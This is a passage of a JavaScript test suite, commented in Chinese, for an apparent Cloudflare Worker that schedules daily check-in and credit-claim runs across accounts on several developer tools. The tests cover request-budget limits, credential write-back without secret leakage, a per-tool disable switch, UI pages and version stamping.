    assert.ok(!kv.store.get(runKey).includes(OLD), "旧串进了运行日志正文（KV 存 30 天，详情页点一下就看得到）");
    assert.ok(!JSON.stringify(kv.metas.get(runKey) || {}).includes(OLD), "旧串进了运行日志 metadata");
    assert.ok(!JSON.stringify(summary).includes(OLD), "旧串进了 /api/tick 的返回值");
  } finally { stub.restore(); }
});

test("[审核P0-2b] 收尾写入不许把 used 顶过自限上限（预约不占位的那笔账）", async () => {
  // fits() 是纯判定、不占位。账号闸只问"还剩 6 笔吗"，那 6 笔并没有被留住：
  // 步骤把额度花光之后，收尾的 5 笔（存进度 + 运行日志 + 读新鲜索引 + 合并写回 + 心跳）
  // 是直写、无人拦截，used 于是越过 45。实测 3 个 WorkBuddy 账号连跑，峰值 49 ——
  // 离平台硬顶 50 只剩 1 次，而撞硬顶是整次调用抛异常、把已跑完账号的收尾写入一起作废。
  const kv = fakeKv();
  for (const uid of ["wb-A", "wb-B", "wb-C"]) seedWorkbuddy(kv, uid);
  const stub = stubUpstream({
    "POST /v2/billing/meter/checkin-activity-status": wbStatus(),
    "POST /v2/billing/meter/daily-checkin": { payload: { credit: 100 } },
    "GET /v2/activity/growth/buddy/travel/status": { payload: { state: "traveling" } },
    "GET /v2/activity/growth/lottery/chances": { payload: { balance: 500 } },
    "POST /v2/activity/growth/lottery/draw": { payload: { credit: 5 } },
    "GET /v2/activity/growth/buddy/quota": { payload: { affordable: 500 } },
    "POST /v2/activity/growth/buddy/open": { payload: { code: 0, results: [{ credit: 3 }] } },
    "GET /v2/activity/growth/tasks": { payload: { tasks: Array.from({ length: 50 }, (_, i) => ({ task_code: `t${i}`, progress: { current: 2, target: 1 }, accept_status: "completed", has_reward: true, reward_credit: 10 })) } },
    "POST /activity/growth/tasks/accept": { payload: { code: 0 } },
    "POST /activity/growth/tasks/t0/claim": { payload: { code: 0, already_claimed: false, credit: 10, energy: 5 } },
    "POST /activity/growth/tasks/t1/claim": { payload: { code: 0, already_claimed: false, credit: 10, energy: 5 } },
    "POST /activity/growth/tasks/t2/claim": { payload: { code: 0, already_claimed: false, credit: 10, energy: 5 } },
    "GET /v2/activity/growth/streak": { payload: { streak: { days: 15 } } },
  });
  try {
    for (let i = 0; i < 8; i += 1) {
      const netBefore = stub.seen.length;
      const { budget } = await wbTick(kv, cst(8) + i * 1800);
      assert.equal(budget.over, 0, `t${i}：used=${budget.used} 越过了自限 ${budget.limit}`);
      assert.ok(budget.used <= budget.limit, `t${i}：used=${budget.used}`);
      // 账本必须与真实发生的一致：used 只数外部 fetch
      // （撞平台 50 硬顶会抛异常作废整轮）。KV 走自家每天 1000 次的独立额度，
      // 不进账本，所以拿 KV 次数去比 used 只会差出那一半。
      const net = stub.seen.length - netBefore;
      assert.equal(budget.used, net, `t${i}：账本记了 ${budget.used} 笔外部请求，实际发生 ${net} 笔`);
    }
    // 就地顺延不许花钱：被账号闸挡下的账号不该留下锁、进度、日志三笔写
    const logs = [...kv.store.keys()].filter((k) => k.startsWith("v1:run:workbuddy:"));
    assert.ok(logs.length > 0, "前提：这一串轮次写过运行日志");
  } finally { stub.restore(); }

  // 换票路径：内核会当场把新串写回 KV（读新鲜 + 写 = 2 笔），
  // 这 2 笔是 KV 写入，走 1000 那份额度，不参与 HTTP 闸门（step.cost 只预约上游请求）。
  // 但它们仍然是真实的 KV 开销，测试要确认换票路径不会因为额外 KV 操作而中断。
  {
    const kv2 = fakeKv();
    seedTrae(kv2, "991099", { expiresAt: cst(10) + 60 });
    let ex = 0;
    const stub2 = stubUpstream({
      "POST /cloudide/api/v3/trae/oauth/ExchangeToken": () => {
        ex += 1;
        return { payload: { Result: { Token: mkJwt({ sub: "x", exp: cst(120) }), RefreshToken: `rt-R${ex}`, TokenExpireAt: cst(120) } } };
      },
      "POST /trae/api/v2/ug/checkin_credits/status": { payload: { checked_in: false, credits: 0, enable: true } },
      "POST /trae/api/v2/ug/checkin_credits/claim": { payload: { code: 0, message: "签到成功", credits: 5 } },
      "POST /trae/api/v2/pay/ide_user_ent_usage": { payload: { usage_summary: { total_amount: 500, consumed_amount: 100 } } },
    });
    try {
      const { budget, summary } = await traeTick(kv2);
      const v = planOf(summary, "trae").accounts[0];
      assert.equal(ex, 1, "前提：这一轮走了临期换票");
      for (const s of v.steps) assert.equal(s.over, 0, `${s.id} 实测超出 cost 预约 ${s.over} 笔`);
      assert.equal(budget.over, 0, `used=${budget.used} 越过了自限 ${budget.limit}`);
      assert.equal(budget.used <= budget.limit, true);
    } finally { stub2.restore(); }
  }
});


// 收尾写入（凭据写回、进度、运行日志、索引写回、心跳）全是 KV，走独立的 1000 额度、
// 撞了只会是那一次调用失败（safe() 吞掉），不会作废整轮 —— 所以没有预留机制
// （见 runner.js 的说明）。
//
// 这条守的不变量：**一轮跑完，外部请求仍未越限** ——
// 包括所有收尾动作在内。这是"不会撞平台 50 硬顶"的直接断言，比钉死某个预留数字有用。
test("[审核P0-2c] 一轮跑完（含收尾）外部请求仍未越限", async () => {
  const kv = fakeKv();
  kv.store.set("v1:tool:rot", "{}");
  kv.store.set("v1:acct:rot:R1", JSON.stringify({
    label: "R1", cred: { seatId: "R1", session: "OLD-SESSION-STRING" }, createdAt: 1, updatedAt: 1,
  }));
  kv.store.set("v1:schedidx:rot", JSON.stringify({ day: null, entries: {} }));
  const tool = {
    id: "rot", name: "轮换夹具", order: 1, summary: "", config: [],
    creds: [{ key: "seatId", label: "席位", required: true }, { key: "session", label: "会话", secret: true }],
    schedule: { resetHour: 0, notBeforeHour: 0, minIntervalSec: 1800, maxDaily: 10, backoff: [] },
    hosts: [HOST_FIX], uidOf: (ctx) => String(ctx.values.seatId || "").trim(),
    steps: [{
      id: "big", label: "大步骤", cost: 40,
      // 如实花掉它预约的 40 笔外部请求，且带回一个要写回的新凭据
      // （写回是 2 笔 **KV**，不占外部请求额度 —— 这正是改动的要点）
      async run(ctx) {
        for (let i = 0; i < 40; i += 1) await ctx.fetch(`https://${HOST_FIX}/big/${i}`, {});
        return { status: "claimed", message: "ok", credits: 1, cred: { session: "NEW-SESSION-STRING" } };
      },
    }],
  };
  const stub = stubUpstream({ "GET /big/0": { payload: { ok: true } } });
  try {
    const { budget, summary } = await tickWith(kv, [tool], 45, cst(10));
    const view = planOf(summary, "rot").accounts[0];
    assert.equal(budget.over, 0,
      `used=${budget.used} 越过自限 ${budget.limit} —— 平台上这是整次调用抛异常、已跑完的账号作废`);
    assert.ok(budget.used <= budget.limit, `used=${budget.used}`);
    assert.equal(view.status, "claimed", "额度够 40 笔就该做完");
    // 这一轮的收尾动作确实发生了（凭据换了新串并落盘），而它们没把账本顶穿：
    // 收尾全是 KV，外部请求账本不该被它污染 —— 停在 40（那 40 笔真实 fetch）
    const saved = JSON.parse(kv.store.get("v1:acct:rot:R1")).cred.session;
    assert.equal(saved, "NEW-SESSION-STRING", "凭据轮换本该写回");
    assert.equal(budget.used, 40, `外部请求账本不该被 KV 污染，实际 ${budget.used}`);
  } finally { stub.restore(); }
});

test("[审核P0-3] 成功路径（HTTP 200 + code:0）必须有断言：blindbox 与 redeem 不许报 error", async () => {
  // 这条测试补的是"测试形状"的洞，不是实现洞：workbuddy 的桩测只用 409/403，
  // 而 `result.status >= 400 || api.codeOf(...)` 在 4xx 时短路，右侧根本不执行 ——
  // 于是 api.codeOf 没被导出这件事，在 11 条 workbuddy 测试全绿的情况下活了很久。
  // 后果不在"报错"上：buddy/open 没有幂等字段，上游已经真的扣了额度、开了盒子，
  // 本地却记成 error、不进进度表 → 下一轮再开一次。
  const kv = fakeKv();
  seedWorkbuddy(kv);
  const stub = stubUpstream({
    "POST /v2/billing/meter/checkin-activity-status": wbStatus(),
    "POST /v2/billing/meter/daily-checkin": { payload: { credit: 100 } },
    "GET /v2/activity/growth/buddy/travel/status": { payload: { state: "traveling" } },
    "GET /v2/activity/growth/lottery/chances": { payload: { balance: 0 } },
    "GET /v2/activity/growth/buddy/quota": { payload: { affordable: 2 } },
    "POST /v2/activity/growth/buddy/open": { payload: { code: 0, results: [{ credit: 3 }] } },
    "GET /v2/activity/growth/tasks": { payload: { tasks: [] } },
    "GET /v2/activity/growth/streak": { payload: { streak: { days: 15 } } },
    "POST /v2/activity/growth/redeem": { payload: { code: 0, credit_granted: 20 } },
  });
  try {
    const { summary } = await wbTick(kv);
    const view = wbView(summary);
    const byId = Object.fromEntries(view.steps.map((s) => [s.id, s]));
    assert.equal(byId.blindbox.status, "claimed", `blindbox 在最普通的成功路径上翻了：${byId.blindbox.message}`);
    assert.equal(byId.redeem.status, "claimed", `redeem 在最普通的成功路径上翻了：${byId.redeem.message}`);
    assert.equal(view.steps.filter((s) => s.status === "error").length, 0,
      view.steps.filter((s) => s.status === "error").map((s) => `${s.id}: ${s.message}`).join("；"));
  } finally { stub.restore(); }
});

// ═══════════ 工具停用开关 ═══════════
//
// 设计要点（照 §6.1 实现，不要凭直觉改）：
//   · 单键 v1:flags 存全部工具，在 runTick 开头读一次贯穿本轮
//   · 判 off 放在读配置 / 列账号之前 —— 停用中的工具一笔 KV 都不花
//   · 停用时绝不删 step / schedidx / acct / lock，重开即续跑
//   · 隐藏「执行」不等于权限：runAccountNow 自己在打上游之前再判一次
//   · 不做「全部停用」总开关（用户明确拒绝过）
const offFlags = (kv, ids) => kv.store.set("v1:flags", JSON.stringify(Object.fromEntries(ids.map((id) => [id, { off: true, at: cst(12) }]))));
const onFlags = (kv, ids) => kv.store.set("v1:flags", JSON.stringify(Object.fromEntries(ids.map((id) => [id, { off: false, at: cst(12) }]))));
// 合成工具的凭据字段一律叫 seatId，所以给第 N 家 seeding 时键前缀也要跟着换。
// 忘了这一步会得到一个"没有账号"的工具，于是"关掉 A 不影响 B"这种断言
// 变成在验证 B 压根没被调度过 —— 假绿。
const seedFor = (kv, toolId, uid) => {
  seedConfig(kv);
  kv.store.set(`v1:acct:${toolId}:${uid}`, JSON.stringify({
    label: uid, cred: { seatId: uid, plan: "pro", session: SECRET_VALUE }, createdAt: 1, updatedAt: 1,
  }));
  kv.store.set(`v1:schedidx:${toolId}`, JSON.stringify({ day: null, entries: {} }));
};

test("[关掉一个工具：连跑 5 轮它一条记录都不留，且一个 KV 键都不碰", async () => {
  const kv = fakeKv();
  const qoder = { ...syntheticTool("qoder"), name: "Qoder" };
  const trae = { ...syntheticTool("trae"), name: "Trae" };
  seedFor(kv, "qoder", "SEATQ1");
  seedFor(kv, "trae", "SEATT1");

  // 基准：两家都开着时 qoder 那一轮真实的键轨迹长度（后面拿它对照"关掉之后 = 0"）
  const base = fakeKv();
  seedFor(base, "qoder", "SEATQ1");
  seedFor(base, "trae", "SEATT1");
  await tickWith(base, [qoder, trae], 45, cst(10));
  const qoderKeysWhenOn = base.countKeys("v1:acct:qoder:") + base.countKeys("v1:tool:qoder") + base.countKeys("v1:schedidx:qoder")
    + base.countKeys("v1:step:qoder:") + base.countKeys("v1:run:qoder:");
  assert.ok(qoderKeysWhenOn > 0, "基准无效：开着的时候本来就没碰 qoder 的键，这套断言测不出东西");

  offFlags(kv, ["qoder"]);
  for (let round = 0; round < 5; round += 1) {
    const mark = kv.mark();
    const { summary } = await tickWith(kv, [qoder, trae], 45, cst(10, round * 30));
    const q = planOf(summary, "qoder");
    assert.equal(q.skipped, "已停用", `第 ${round + 1} 轮：停用的工具不该进调度`);
    assert.deepEqual(q.accounts, [], `第 ${round + 1} 轮：停用工具名下出现了账号`);
    // 判据 1 的核心：关掉的那家一个 KV 键都不许碰 —— 读配置、列账号也都算。
    // 只断言"没记日志"是不够的：日志只在真的有账号跑过时才写，
    // 而"读了配置、列了账号、什么都没跑"正是开关插错位置时会露出的形态。
    assert.equal(kv.countKeys("v1:tool:qoder", mark), 0, `第 ${round + 1} 轮：停用期间仍读了 qoder 的配置`);
    assert.equal(kv.countKeys("v1:acct:qoder:", mark), 0, `第 ${round + 1} 轮：停用期间仍列了 qoder 的账号`);
    assert.equal(kv.countKeys("v1:schedidx:qoder", mark), 0, `第 ${round + 1} 轮：停用期间仍读了 qoder 的调度索引`);
  }
  assert.equal(logKeys(kv).filter((k) => k.includes("qoder")).length, 0, "/runs 里不该出现任何 qoder 新记录");
  // 判据 5：关 A 不影响 B/C 的调度与计数
  assert.ok(logKeys(kv).some((k) => k.includes("trae")), "关掉 A 不该让 B 也停下");
});

test("[停用期间删不得任何东西：重开后当天进度接着做，已完成的那步不重做", async () => {
  // 判据 2。停用只是"不跑"，不是"忘掉"：删掉 step / schedidx 的话，
  // 重开后就变成从零开始，WorkBuddy 那种 6 步的账号会重打一遍上游（其中 buddy/open 真扣额度）。
  const kv = fakeKv();
  seedAccount(kv, "SEATD1");
  const runs = [];
  const tool = (steps) => syntheticTool("fix", steps);
  // 一步成功 + 一步极贵（装不下）→ 正好造出"做了一半"的形态
  const steps = [
    { id: "a", label: "甲", cost: 3, async run() { runs.push("a"); return { status: "claimed", message: "甲成了", credits: 1 }; } },
    { id: "b", label: "乙", cost: 30, async run() { runs.push("b"); return { status: "claimed", message: "乙成了", credits: 1 }; } },
    { id: "c", label: "丙", cost: 3, async run() { runs.push("c"); return { status: "claimed", message: "丙成了", credits: 1 }; } },
  ];
  // 先跑一轮：a 做成，b 装不下顺延
  const first = await tickWith(kv, [tool(steps)], 22, cst(10));
  assert.equal(first.summary.plan[0].accounts[0].steps[0].status, "claimed", "前置：这一轮该做成 a");
  assert.equal(first.summary.plan[0].accounts[0].steps[1].status, "deferred", "前置：b 该装不下");
  const done = Object.keys(JSON.parse(kv.store.get("v1:step:fix:SEATD1")).done);
  assert.deepEqual(done, ["a"], "前置：进度键里只该有 a");

  // 关掉，两小时后再打开（锁的 TTL 90s，靠虚拟时钟过期）
  offFlags(kv, ["fix"]);
  const mark = kv.mark();
  const gap = await tickWith(kv, [tool(steps)], 45, cst(12));
  assert.equal(gap.summary.plan[0].skipped, "已停用");
  // 判据 2 的字面要求：这几类键一个都不许少
  assert.ok(kv.store.has("v1:step:fix:SEATD1"), "停用把步骤进度删了：重开后要从零开始，6 步的账号会重打一遍上游");
  assert.ok(kv.store.has("v1:acct:fix:SEATD1"), "停用把账号记录删了");
  assert.ok(kv.store.has("v1:schedidx:fix"), "停用把调度索引删了：lastAt 归零会让所有账号挤成同一批");
  assert.deepEqual(Object.keys(JSON.parse(kv.store.get("v1:step:fix:SEATD1")).done), ["a"],
    "停用期间进度键被改动了：重开后会重做已完成的步骤");
  assert.equal(kv.countKeys("v1:step:fix:", mark), 0, "停用期间碰了步骤进度键");
  assert.equal(kv.countKeys("v1:acct:fix:", mark), 0, "停用期间碰了账号记录");
  assert.equal(kv.countKeys("v1:schedidx:fix", mark), 0, "停用期间碰了调度索引");

  // 重新打开 → 接着做，且 a 不重做
  onFlags(kv, ["fix"]);
  runs.length = 0;
  const back = await tickWith(kv, [tool(steps)], 45, cst(12, 5));
  const view = back.summary.plan[0].accounts[0];
  assert.deepEqual(runs, ["b", "c"], `重开后该从 b 接着做，实际跑了 ${JSON.stringify(runs)} —— a 被重做了`);
  assert.equal(view.steps[0].reused, true, "a 是复用，不该真的打上游");
  assert.equal(view.status, "claimed", "三步做完就该是成功领取");
});

test("[停用跨过 resetHour 再打开：按新逻辑日照常从头跑", async () => {
  // 判据 3。这是 loadProgress 的既有行为（跨 day 视为全未做），**不该**为开关特殊化。
  // 写这条测试正是为了钉住它：哪天有人给开关加个"保留进度"逻辑，跨天那次的重跑就没了。
  const kv = fakeKv();
  seedAccount(kv, "SEATR1");
  const ran = [];
  const steps = [
    { id: "a", label: "甲", cost: 3, async run() { ran.push("a"); return { status: "claimed", message: "甲", credits: 1 }; } },
    { id: "b", label: "乙", cost: 30, async run() { ran.push("b"); return { status: "claimed", message: "乙", credits: 1 }; } },
  ];
  await tickWith(kv, [syntheticTool("fix", steps)], 22, cst(10));
  assert.deepEqual(ran, ["a"], "前置：D 日只做成了 a");

  offFlags(kv, ["fix"]);
  // 停用期间跨过 10:00 的日界（cst(10,40) 是 D+1 日 10:40，不是当天 10:40 ——
  // DAY 定在 D 日 00:00，加 10 小时 40 分仍在 D 日。这里必须真跨天，
  // 否则验的是"同一天隔 40 分钟"，而那种情况本来就该复用进度）
  await tickWith(kv, [syntheticTool("fix", steps)], 45, cst(34, 40));
  onFlags(kv, ["fix"]);
  ran.length = 0;
  const next = await tickWith(kv, [syntheticTool("fix", steps)], 45, cst(35, 10));
  // 新的一天预算充足，a 与 b 都会真跑。关键不是"只跑 a"，而是 **a 又跑了一次**：
  // 昨天做过的步骤不会被当成已完成而跳过。
  assert.ok(ran.includes("a"), `新逻辑日该从头跑（a 必须再做一次），实际 ${JSON.stringify(ran)}`);
  assert.equal(!!next.summary.plan[0].accounts[0].steps[0].reused, false, "新的一天不该复用昨天的进度");
  // 全部步骤结清后进度键会被 clearProgress 删掉（这是既有行为），所以"记在哪一天"
  // 要看调度索引里的 lastStatusDate —— 它证明这一轮归属的是新逻辑日。
  assert.equal(schedEntryOf(kv, "fix", "SEATR1").lastStatusDate, logicalDay(0, cst(35, 10)),
    "这一轮该记在新逻辑日下，而不是把昨天的归属留着");
  // attempts 是**当天**计数（跨日归零），所以新的一天从 1 重新开始 —— 这正是
  // maxDaily 按天生效的实现方式。若哪天它变成累计值，maxDaily 就会跨日失效。
  assert.equal(schedEntryOf(kv, "fix", "SEATR1").attempts, 1, "attempts 该按天归零，而不是累计");
  assert.equal(schedEntryOf(kv, "fix", "SEATR1").attemptsDate, logicalDay(0, cst(35, 10)));
});

fixtureTest("[停用中直接 POST 手动执行：被拒绝，且一个上游请求都不许发", async () => {
  // 判据 4。界面上「执行」按钮已经隐藏了，但隐藏不等于权限 ——
  // 直接敲 URL 不该绕过开关。断言必须落在 stub.seen 上：
  // 只断言"页面返回了拒绝"的话，把 run() 换成"先发请求再拒绝"照样绿。
  const kv = fakeKv();
  seedAccount(kv, "SEATX1");
  const stub = stubUpstream({ "POST /stub/claim": { payload: { ok: true } } });
  const tool = {
    ...syntheticTool("fix", [{ id: "claim", label: "领取", cost: 3, async run(ctx) {
      await ctx.fetch("https://stub.example/stub/claim", { method: "POST", body: "{}" });
      return { status: "claimed", message: "不该走到这里", credits: 1 };
    } }]),
    hosts: ["stub.example"],
  };
  try {
    const toolId = tool.id;
    kv.store.set("v1:tool:fix", JSON.stringify({ portal: "cn", timeoutSec: "15" }));
    offFlags(kv, [toolId]);
    const view = await runAccountNow({ env: envFor(kv), budget: makeBudget(45), tool, uid: "SEATX1", trigger: "manual", now: cst(10) });
    assert.equal(view.status, "error", "停用中的工具不该被手动执行");
    assert.match(view.message, /已停用/, `回执要说清为什么：${view.message}`);
    assert.equal(stub.seen.length, 0, `被拒绝了却还是发了 ${stub.seen.length} 个上游请求：隐藏按钮不等于权限`);
    // 走路由也一样拒
    const page = await hit("/account/fix/SEATX1/run", { method: "POST", body: form({ pwd: PASSWORD }), env: envFor(kv) });
    assert.match(page.text, /已停用/, "页面上要看得见拒绝的原因");
    assert.equal(stub.seen.length, 0, "直接敲 URL 绕过了开关");

    // 打开后同一条路由就该真跑 —— 证明刚才的拒绝不是"路由坏了"
    onFlags(kv, [toolId]);
    const allowed = await runAccountNow({ env: envFor(kv), budget: makeBudget(45), tool, uid: "SEATX1", trigger: "manual", now: cst(10) });
    assert.equal(allowed.status, "claimed", "开关打开后手动执行该真的能跑：拒绝不是路由坏了");
    assert.equal(stub.seen.length, 1);
  } finally { stub.restore(); }
});

fixtureTest("[界面：停用的卡片变暗 + 显示开关状态，停用中隐藏「执行」保留「测试」", async () => {
  const kv = fakeKv();
  const env = envFor(kv);
  await createAccount(env, kv);
  // 必须先造一个"需要处理"的账号，否则红条那一条根本无从验证：
  // stuck 为 0 时红条两条分支都渲染成空，改代码它照样绿 —— 那是空断言。
  kv.store.set("v1:schedidx:fix", JSON.stringify({
    day: null, entries: { ABCD1234: { ...schedOf(), lastStatus: "login_required", lastStatusDate: logicalDay(0, cst(10)) } },
  }));

  const on = await authed("/", env);
  assert.match(on.text, /1 个账号需要处理/, "前置：开着的时候红条该亮");

  offFlags(kv, ["fix"]);
  const home = await authed("/", env);
  assert.match(home.text, /已停用/, "卡片上要看得见这个工具停着");
  assert.match(home.text, /class="card dim"/, "停用的卡片要变暗（复用 .dim）");
  // 停用中不亮红条，但"需要处理"的数字照常显示 —— 下线中的工具报错不是用户的待办，
  // 而用户点进去仍要看得见停在哪、为什么停。
  assert.doesNotMatch(home.text, /1 个账号需要处理/, "停用中不该亮红条");
  assert.match(home.text, /1 个账号（停用中，恢复后仍要处理）/, "停用中仍要如实显示待处理数量");
  // 进度与最后结果照常显示：用户要的是"我知道它不动，但我也知道它停在哪"
  assert.match(home.text, /今日完成/, "停用中也要显示今日进度");
  assert.ok(home.text.includes("/tool/fix/toggle"), "卡片上要有开关");

  const page = await authed("/tool/fix", env);
  assert.ok(!page.text.includes(">执行<"), `停用中不该显示「执行」：${page.text.match(/<button[^>]*>[^<]*/g)?.join(" | ")}`);
  assert.ok(page.text.includes(">测试<"), "停用中要保留「测试」");
  assert.match(page.text, /已停用/, "工具页要说明停用语义");
  assert.doesNotMatch(page.text, /个账号需要你处理/, "停用中工具页也不该亮红条");
  assert.match(page.text, /有 1 个账号处于失败或需重新登录状态/, "停用中要如实说明还有几个待处理");
});

fixtureTest("[开关切换是 POST：成功回执跳回总览，不许 GET 改状态", async () => {
  const kv = fakeKv();
  const env = envFor(kv);
  await createAccount(env, kv);
  assert.equal((await authed("/tool/fix/toggle", env)).status, 404, "GET 不该改状态");

  const off = await hit("/tool/fix/toggle", { method: "POST", body: form({ pwd: PASSWORD }), env });
  assert.equal(off.status, 303);
  assert.ok(off.headers.get("location").includes("/?"), `该跳回总览，实际 ${off.headers.get("location")}`);
  assert.deepEqual(JSON.parse(kv.store.get("v1:flags")).fix.off, true);
  const home = await hit(off.headers.get("location"), { env });
  assert.match(home.text, /已停用/, "回执要说清楚");

  const on = await hit("/tool/fix/toggle", { method: "POST", body: form({ pwd: PASSWORD }), env });
  assert.equal(JSON.parse(kv.store.get("v1:flags")).fix.off, false);
  const back = await hit(on.headers.get("location"), { env });
  assert.match(back.text, /已恢复/, "恢复也要有回执");
  assert.doesNotMatch(back.text, /class="card dim"/, "恢复后卡片不该还暗着");
});

test("[不做「全部停用」总开关：停用标记只影响该工具自己", async () => {
  // 用户明确拒绝过"全部停用"。这条把它钉住：任何一个工具的 off 都不许波及其它工具。
  const kv = fakeKv();
  const tools = ["fix", "t2", "t3"].map((id) => syntheticTool(id));
  tools.forEach((t, i) => seedFor(kv, t.id, `SEAT${i}1`));
  offFlags(kv, ["t2"]);
  const { summary } = await tickWith(kv, tools, 45, cst(10));
  const skipped = summary.plan.filter((p) => p.skipped).map((p) => p.tool);
  assert.deepEqual(skipped, ["t2"], `只有 t2 该被跳过，实际 ${JSON.stringify(skipped)}`);
  assert.equal(planOf(summary, "fix").accounts.length, 1, "fix 该照常跑");
  assert.equal(planOf(summary, "t3").accounts.length, 1, "t3 该照常跑");
  // 存储形状：单键存全部工具，不是每工具一个键（那会让读一次变成 N 次 get）
  assert.deepEqual(Object.keys(JSON.parse(kv.store.get("v1:flags"))), ["t2"]);
});

fixtureTest("[/api/state 报出停用状态，说明页写清开关语义", async () => {
  const kv = fakeKv();
  const env = envFor(kv);
  await createAccount(env, kv);
  offFlags(kv, ["fix"]);

  const state = JSON.parse((await authed("/api/state", env)).text);
  assert.equal(state.stage, 5);
  const off = state.tools.find((t) => t.id === "fix");
  assert.equal(off.off, true, "api/state 要能看出这个工具停着，否则外部看板看不出开关状态");
  assert.equal(state.tools.find((t) => t.id === "qoder").off, false, "没标记的默认是开启，不许因为读不到就当成停用");

  const help = await authed("/help", env);
  assert.match(help.text, /没有/, "说明页要提到这件事");
  assert.match(help.text, /全部停用/, "说明页要写明没有「全部停用」总开关，免得用户去找");
  assert.match(help.text, /一条都不删/, "说明页要写清停用不删数据 —— 这是最该被知道的一条");
});

test("[说明页不许出现开发进度", async () => {
  // /help 是使用者看的操作说明。「阶段 N · 已完成 / 待做」这类内部工程进度
  // 对使用者无用，而且没有任何机制会更新它 —— 只会过期成永久的谎言。
  const res = await authed("/help", envFor(fakeKv()));
  for (const leak of ["阶段进度", "阶段 1", "已完成 —", "待做 —", "接三家", "会管"]) {
    assert.ok(!res.text.includes(leak), `说明页漏出了开发进度「${leak}」`);
  }
  // 删掉进度表不能连带删掉真内容：状态词表与工具清单必须还在
  assert.match(res.text, /状态词汇表/, "状态词表是长期有效的操作信息，不该跟着进度表一起没掉");
  assert.match(res.text, /已注册的工具/);
});

test("页面底部有版本号与 GitHub 链接", async () => {
  const res = await authed("/", envFor(fakeKv()));
  // 版本号 yyyy-MM-dd:HHMM（北京时间）由 tools/bump-version.mjs 在部署前写入，footer 全站共用
  assert.match(res.text, /class="ft">\d{4}-\d{2}-\d{2}:\d{4}</, "版本号缺失或格式不对");
  assert.ok(res.text.includes('href="https://github.com/chevy222/app-cf-checkin"'), "GitHub 链接缺失");
  assert.ok(res.text.includes("Powered by GitHub"));
});

test("版本号 = 构建时刻（北京时间 HHMM）：只看时钟，不看现版本", () => {
  assert.equal(stampFor("2026-10-02T14:47"), "2026-10-02:1447");
  assert.equal(stampFor("2026-10-02T09:05"), "2026-10-02:0905", "个位数的时/分要补零，footer 的格式断言盯着它");
  assert.equal(stampFor("2026-10-03T00:00"), "2026-10-03:0000");
  // 契约锁：这个函数**不许**再接收"现版本"参数。一旦加回来，版本号又会被仓库里
  // 那个陈旧值钉住（刷新看不出更新的来源），或者退化成"同一个值算两次还是它"。
  assert.equal(stampFor.length, 1, "不要重新引入「现版本」参数");
});

test("[注册表里只有六家真实工具，夹具不许留在里面", async () => {
  // 夹具一旦留在注册表里就会产生真实副作用：占导航一格、被 cron 每 30 分钟调度一次、
  // 往 /runs 写假记录。演示工具不该有这些。所以它只在测试里临时注入。
  assert.deepEqual(TOOLS.map((t) => t.id), ["qoder", "trae", "workbuddy", "69yun", "doubao", "minimax"],
    `注册表不该含夹具或多出别的东西：${TOOLS.map((t) => t.id).join(", ")}`);
  assert.equal(TOOLS.includes(FIXTURE), false, "夹具被留在注册表里了");

  // 反过来也要成立：夹具必须仍然覆盖内核里只有它能走到的分支，否则
  // creds 里的 select 与 config 里的 select 会变成无人验证的活代码，
  // 而它们是「加第 N 个工具」契约的一半。
  assert.equal(typeof FIXTURE.uidOf, "function", "夹具必须声明 uidOf");
  assert.ok(FIXTURE.creds.some((f) => f.type === "select"), "夹具必须有一个 select 凭据");
  assert.ok(FIXTURE.config.some((f) => f.type === "select" && f.required), "夹具必须有一个必填的 select 配置项");
  // 且它真的能走通路由（注入 → 请求 → 落 KV → 摘掉）
  const kv = fakeKv(); const env = envFor(kv);
  const inside = await withFixtureTool(async () => {
    const res = await hit("/account/fix/new", {
      method: "POST", env, body: form({ pwd: PASSWORD, label: "夹具号", session: SECRET_VALUE, plan: "pro", seatId: "SEAT0001" }),
    });
    return { status: res.status, stored: kv.store.has("v1:acct:fix:SEAT0001") };
  });
  assert.equal(inside.status, 303, "注入期间路由该认得夹具");
  assert.equal(inside.stored, true, "uidOf 该把凭据算出的标识当 uid 存下来");
  assert.equal(TOOLS.includes(FIXTURE), false, "withFixtureTool 跑完必须把夹具摘掉，否则会漏给后面的测试");
  assert.equal((await authed("/tool/fix", env)).status, 404, "摘掉之后路由不该再认得它");
});

test("[uidField 已彻底删除：契约里只剩 uidOf 一个来源", async () => {
  // uidField 不是一种能力，是 uidOf 的语法糖（uidField: "x" ≡ uidOf: c => c.values.x）。
  // 留着它等于在契约里多放一个"必须和 uidOf 保持行为一致"的分支，而没有任何机制
  // 能保证这一点。三家在用的都是 uidOf，没有任何工具的身份是表单上的明面字段。
  const { readFileSync } = await import("node:fs");
  const files = [
    "src/core/router.js", "src/core/accounts.js", "src/ui/pages/tool.js",
    "src/tools/index.js", "src/ui/forms.js", "src/core/scheduler.js", "src/core/runner.js",
  ];
  for (const file of files) {
    const text = readFileSync(file, "utf8");
    // 只看代码：注释里提到 uidField 是解释为什么删的，属于这个项目最有价值的知识
    const code = text.split("\n").filter((line) => !line.trim().startsWith("//")).join("\n");
    assert.ok(!code.includes("uidField"), `${file} 的代码里还有 uidField`);
  }
  // 注册表自检现在只认 uidOf
  assert.deepEqual(TOOLS.map((t) => typeof t.uidOf), ["function", "function", "function", "function", "function", "function"],
    "六家工具都必须声明 uidOf");
  // 少声明 uidOf 要在**模块加载时**就报错（部署时直接失败，而不是第一次建号才炸）。
  // 断言自检里那条判定确实在，别让它被改松。
  const entry = readFileSync("src/tools/index.js", "utf8");
  assert.match(entry, /if \(!tool\.uidOf\) bad\(/, "自检必须有一条「缺 uidOf 就报错」的判定");
  assert.ok(!/uidField/.test(entry.split("\n").filter((l) => !l.trim().startsWith("//")).join("\n")),
    "注册表自检里不该再有 uidField");
  // 表单文案只有一种形态了
  const form = readFileSync("src/ui/pages/tool.js", "utf8");
  assert.match(form, /保存时从凭据里自动解出，不用另外填/);
  assert.doesNotMatch(form, /自动得出/, "uidField 那句文案该随之消失");
});

test("[图标内联在 data URI 里，且必须是 PNG", async () => {
  // 图标走内联而不是 public/ + Static Assets：public/ 下的文件由 Cloudflare
  // 直接伺服、绕过 Worker，也就绕过了 ?pwd= 那道闸。内联让图标和其它界面一样在闸后。
  // 这条断言守的是那个决定 —— 哪天有人改成外链，图标就变成无口令可拿的资源了。
  for (const [id, uri] of Object.entries(ICONS)) {
    assert.ok(uri.startsWith("data:image/png;base64,"), `${id} 必须是内联的 PNG data URI`);
    const b64 = uri.slice("data:image/png;base64,".length);
    // PNG 头 8 字节签名 + 4 长度 + 4 类型"IHDR" = 16，宽高在其后 8 字节 → 前 24 字节。
